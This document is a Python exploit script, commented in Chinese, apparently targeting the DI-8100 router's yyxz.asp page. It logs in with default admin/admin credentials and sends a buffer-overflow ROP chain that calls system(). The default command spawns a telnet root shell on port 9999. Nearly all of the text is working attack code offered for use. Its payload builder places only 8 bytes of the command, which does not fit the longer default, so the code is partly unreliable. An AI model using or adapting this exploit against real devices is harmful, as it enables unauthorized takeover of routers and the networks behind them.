#!/usr/bin/env python3
import requests
import sys
import argparse
from pwn import *

# ---------- 硬编码地址（务必替换为实际固件中的值）----------
SYSTEM_ADDR  = 0x00483FE0      # system PLT 地址
GADGET_A0_SP = 0x0040e7e4      # addiu $a0, $sp, 0x18 ; ... ; jr $ra
GP_VALUE     = 0x5D6E30        # .got 段起始地址

def login(session, target):
    """登录路由器，检查响应内容中的跳转特征"""
    url = f"http://{target}/login.cgi"
    data = {"user": "admin", "password": "admin"}
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    try:
        r = session.post(url, data=data, headers=headers, timeout=10)
        # 成功特征：返回200且包含 index.htm 或 window.open
        if r.status_code == 200 and ("index.htm" in r.text or "window.open" in r.text):
            print("[+] 登录成功")
            return True
        print("[-] 登录失败，响应内容未包含预期跳转")
        return False
    except Exception as e:
        print(f"[-] 登录异常: {e}")
        return False

def build_payload(offset, cmd):
    """构造 ROP 链，将 cmd 字符串传给 system()"""
    # 命令字符串以4字节对齐且以\x00结尾
    if len(cmd) % 4 != 0:
        cmd += b"\x00" * (4 - (len(cmd) % 4))
    else:
        cmd += b"\x00" * 4

    chunks = [cmd[i:i+4] for i in range(0, len(cmd), 4)]
    if len(chunks) < 2:
        chunks.append(b"\x00"*4)

    payload  = b"A" * offset
    payload += p32(GADGET_A0_SP)      # gadget 地址
    payload += p32(0x41414141) * 3    # 填充（对应 lw $v0, ... 等指令）
    payload += p32(GP_VALUE)          # $gp
    payload += p32(0x41414141)        # 填充
    payload += chunks[0]              # 命令前4字节（$a0 指向此处）
    payload += chunks[1]              # 命令后4字节
    payload += p32(SYSTEM_ADDR)       # 返回地址覆盖为 system
    return payload

def main():
    parser = argparse.ArgumentParser(description="DI-8100 yyxz.asp ROP (system)")
    parser.add_argument("--target", required=True, help="路由器 IP")
    parser.add_argument("--offset", type=int, required=True, help="溢出偏移量（如 260）")
    parser.add_argument("--cmd", default="telnetd -l /bin/sh -p 9999", help="要执行的命令")
    args = parser.parse_args()

    session = requests.Session()
    if not login(session, args.target):
        sys.exit(1)

    cmd = args.cmd.encode() + b"\x00"
    payload = build_payload(args.offset, cmd)

    url = f"http://{args.target}/yyxz.asp"
    data = {"id": payload}
    print(f"[*] 发送 {len(payload)} 字节 payload...")
    try:
        r = session.post(url, data=data, timeout=5)
        print(f"[+] 响应码: {r.status_code}")
    except requests.exceptions.ConnectionError:
        print("[+] 连接断开，设备可能已执行命令或崩溃")
        print(f"[*] 尝试连接: telnet {args.target} 9999")
    except Exception as e:
        print(f"[-] 错误: {e}")

if __name__ == "__main__":
    main()
